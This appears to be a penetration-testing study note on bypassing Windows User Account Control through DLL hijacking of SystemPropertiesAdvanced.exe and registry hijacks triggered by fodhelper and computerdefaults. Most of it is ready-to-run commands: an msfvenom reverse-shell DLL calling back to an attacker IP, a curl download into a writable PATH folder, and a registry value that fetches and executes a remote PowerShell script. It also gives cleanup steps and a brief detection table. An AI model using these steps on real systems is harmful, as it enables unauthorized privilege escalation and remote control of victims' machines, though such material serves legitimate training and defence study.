# 14 — User Account Control (UAC) Bypass
> 🏛️ [[🏛️ HOME]]  ·  [[🗂️ WINPE_HUB]]

> [!TLDR]
> **WHEN:** You have a local administrator account, but commands run with medium integrity (standard user token) due to Admin Approval Mode (AAM).
>
> **FLOW:** CHECK UAC STATUS → IDENTIFY WINDOWS BUILD → SELECT BYPASS METHOD (DLL HIJACK / REGISTRY) → EXECUTE → VERIFY HIGH INTEGRITY
>
> **PRIMARY CHECKS:** `EnableLUA`, `ConsentPromptBehaviorAdmin`, `whoami /groups`, `UACME`
>
> **GOAL:** Spawn a process with a high-integrity (elevated) token without triggering a UAC consent prompt.

---

## 🎯 OBJECTIVE

Exploit design flaws in Windows auto-elevating binaries. By leveraging DLL search order hijacking or registry modifications, trick a trusted, auto-elevating process into executing malicious code or commands with elevated privileges.

---

# 🔎 01 — DISCOVERY

## Automated

```powershell
# WinPEAS will flag UAC status and potential bypasses
.\winPEAS.exe quiet cmd
```

## Manual

### UAC Configuration Check

```cmd
# Check if UAC is enabled (1 = Enabled, 0 = Disabled)
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v EnableLUA

# Check UAC prompt level for admins
REG QUERY HKEY_LOCAL_MACHINE\Software\Microsoft\Windows\CurrentVersion\Policies\System\ /v ConsentPromptBehaviorAdmin
# 0x0 = Elevate without prompting (UAC effectively disabled)
# 0x2 = Prompt for consent for non-Windows binaries
# 0x5 = Always notify (Highest security, harder to bypass)
```

### Environment Assessment

```cmd
# Check current integrity level
whoami /groups | findstr "Mandatory Label"

# Check Windows Build (Critical for bypass selection)
[environment]::OSVersion.Version

# Check user-writable PATH directories
cmd /c echo %PATH%
# Look for: C:\Users\forend\AppData\Local\Microsoft\WindowsApps\
```

> [!CHECK]  
> **Look for:**
> - `Mandatory Label\Medium Mandatory Level` (Confirming UAC is restricting you).
> - Windows 10 Build 14393+ (Required for `SystemPropertiesAdvanced.exe` bypass).
> - Writable directories early in the system `PATH`.

---

# 🧭 02 — DECISION TREE

```text
                     MEDIUM INTEGRITY ADMIN
                          │
                          ▼
                 Check UAC Level
                    │
                    ▼
                 ConsentPromptBehaviorAdmin == 0x0?
                    │           │
                   YES          NO (0x2 or 0x5)
                    │           │
                    ▼           ▼
              Just run       Check Windows Build
              as Admin           │
                                 ▼
                            Build >= 14393?
                                 │           │
                                YES          NO
                                 │           │
                                 ▼           ▼
                          DLL Hijack      Registry Bypass
                          (UACME #54)     (fodhelper/computerdefaults)
                                 │           │
                                 ▼           ▼
                          Execute &      Execute &
                          Verify         Verify
```

---

# 💥 03 — EXPLOITATION

## Attack Vector 1 — DLL Hijacking (UACME #54)

> [!WHEN]  
> Windows 10 Build 14393+ (Version 1607). Targets `SystemPropertiesAdvanced.exe` (32-bit), which auto-elevates and looks for `srrstr.dll`.

### CHECK
Verify the target binary exists and the `WindowsApps` folder is writable.
```cmd
dir C:\Windows\SysWOW64\SystemPropertiesAdvanced.exe
dir C:\Users\forend\AppData\Local\Microsoft\WindowsApps\
```

### EXPLOIT
```bash
# 1. Generate malicious DLL on attack machine
msfvenom -p windows/x64/shell_reverse_tcp LHOST=172.16.5.200 LPORT=4444 -f dll > srrstr.dll

# 2. Host via HTTP
python3 -m http.server 8080
```

```powershell
# 3. Download to user-writable PATH location on target
curl http://172.16.5.200:8080/srrstr.dll -o "C:\Users\forend\AppData\Local\Microsoft\WindowsApps\srrstr.dll"

# 4. Execute the auto-elevating binary
C:\Windows\SysWOW64\SystemPropertiesAdvanced.exe
```

### NEXT
Catch the reverse shell on your attack machine.

---

## Attack Vector 2 — Registry Bypass (`fodhelper.exe`)

> [!WHEN]  
> Windows 10, and you prefer a fileless, registry-based approach. `fodhelper.exe` auto-elevates and checks `HKCU\Software\Classes\ms-settings\Shell\Open\command`.

### EXPLOIT
```cmd
# 1. Create the registry key structure
REG ADD HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe /c powershell -ep bypass -c \"IEX(New-Object Net.WebClient).DownloadString('http://172.16.5.200/rev.ps1')\"" /f

# 2. Add the DelegateExecute value (required for the bypass to work)
REG ADD HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ /f

# 3. Trigger the auto-elevating binary
fodhelper.exe
```

### NEXT
The payload executes with high integrity. Clean up the registry key immediately after.

---

## Attack Vector 3 — Alternative Auto-Elevating Binaries

> [!WHEN]  
> Primary methods are blocked or patched.

### EXPLOIT
```cmd
# Computerdefaults (Similar to fodhelper)
REG ADD HKCU\Software\Classes\ms-settings\Shell\Open\command /d "cmd.exe" /f
REG ADD HKCU\Software\Classes\ms-settings\Shell\Open\command /v DelegateExecute /t REG_SZ /f
computerdefaults.exe

# Perfmon + MMC (Older Windows 7/10 builds)
# Requires placing a malicious .msc file and triggering perfmon
```

---

# 🧪 04 — VERIFICATION

After exploitation:

```cmd
# Verify integrity level
whoami /groups | findstr "Mandatory Label"
# Expected: Mandatory Label\High Mandatory Level

# Verify privileges
whoami /priv
# Expected: SeDebugPrivilege, SeBackupPrivilege, SeRestorePrivilege enabled
```

> [!SUCCESS]  
> You have successfully bypassed UAC and obtained an elevated token.

---

# 🧹 05 — CLEANUP

> [!WARNING]  
> UAC bypasses leave clear forensic artifacts (registry keys, dropped DLLs).

### Action
```cmd
# Remove malicious DLL
del "C:\Users\forend\AppData\Local\Microsoft\WindowsApps\srrstr.dll"

# Remove registry keys (if using fodhelper/computerdefaults)
REG DELETE HKCU\Software\Classes\ms-settings\Shell\Open\command /f

# Kill any lingering processes
taskkill /F /IM SystemPropertiesAdvanced.exe
```

---

# 🗺️ 06 — EXAM MENTAL MODEL

```text
UAC BYPASS
│
├── Check Integrity (whoami /groups)
├── Check UAC Level (EnableLUA, ConsentPrompt)
├── Check Windows Build
├── Method A: DLL Hijack (WindowsApps + SystemPropertiesAdvanced)
├── Method B: Registry (fodhelper + DelegateExecute)
└── Verify High Integrity
```

---

# ⚡ 07 — QUICK REFERENCE

|Goal|Command|
|---|---|
|Check UAC|`REG QUERY ... /v EnableLUA`|
|Check Integrity|`whoami /groups \| findstr "Mandatory"`|
|Gen Malicious DLL|`msfvenom -p windows/x64/shell_reverse_tcp ... -f dll`|
|DLL Hijack Trigger|`C:\Windows\SysWOW64\SystemPropertiesAdvanced.exe`|
|Fodhelper Reg Add|`REG ADD HKCU\...\ms-settings\Shell\Open\command /d "cmd" /f`|
|Fodhelper Delegate|`REG ADD ... /v DelegateExecute /t REG_SZ /f`|
|Fodhelper Trigger|`fodhelper.exe`|

---

# 🛡️ 08 — DEFENSIVE NOTES

|Attack Vector|Detection|Mitigation|
|---|---|---|
|DLL Hijacking|Sysmon Event ID 7 (Image loaded from unusual path)|AppLocker/WDAC; Monitor `WindowsApps` writes|
|Registry Bypass|Sysmon Event ID 13 (Registry value set in HKCU Classes)|Monitor `DelegateExecute` creation; Restrict registry editing|
|Auto-Elevation|Sysmon Event ID 1 (Process creation with high integrity)|Set `ConsentPromptBehaviorAdmin` to `0x2` or `0x5`|

---

# 🧠 09 — MUST REMEMBER

> [!ABSTRACT]  
> **UAC is a convenience feature, not a security boundary.** Its primary goal is to prevent silent installations, not stop a determined local administrator. If you are a local admin, UAC is merely a speed bump.

> [!TLDR]  
> **1. Check Build → 2. Pick Method (DLL or Registry) → 3. Stage Payload → 4. Trigger Auto-Elevating Binary → 5. Verify High Integrity.**

---

---
> [!INFO] 🗂️ Navigation
> Section hub → [[🗂️ WINPE_HUB]]  ·  Manual home → [[README]]

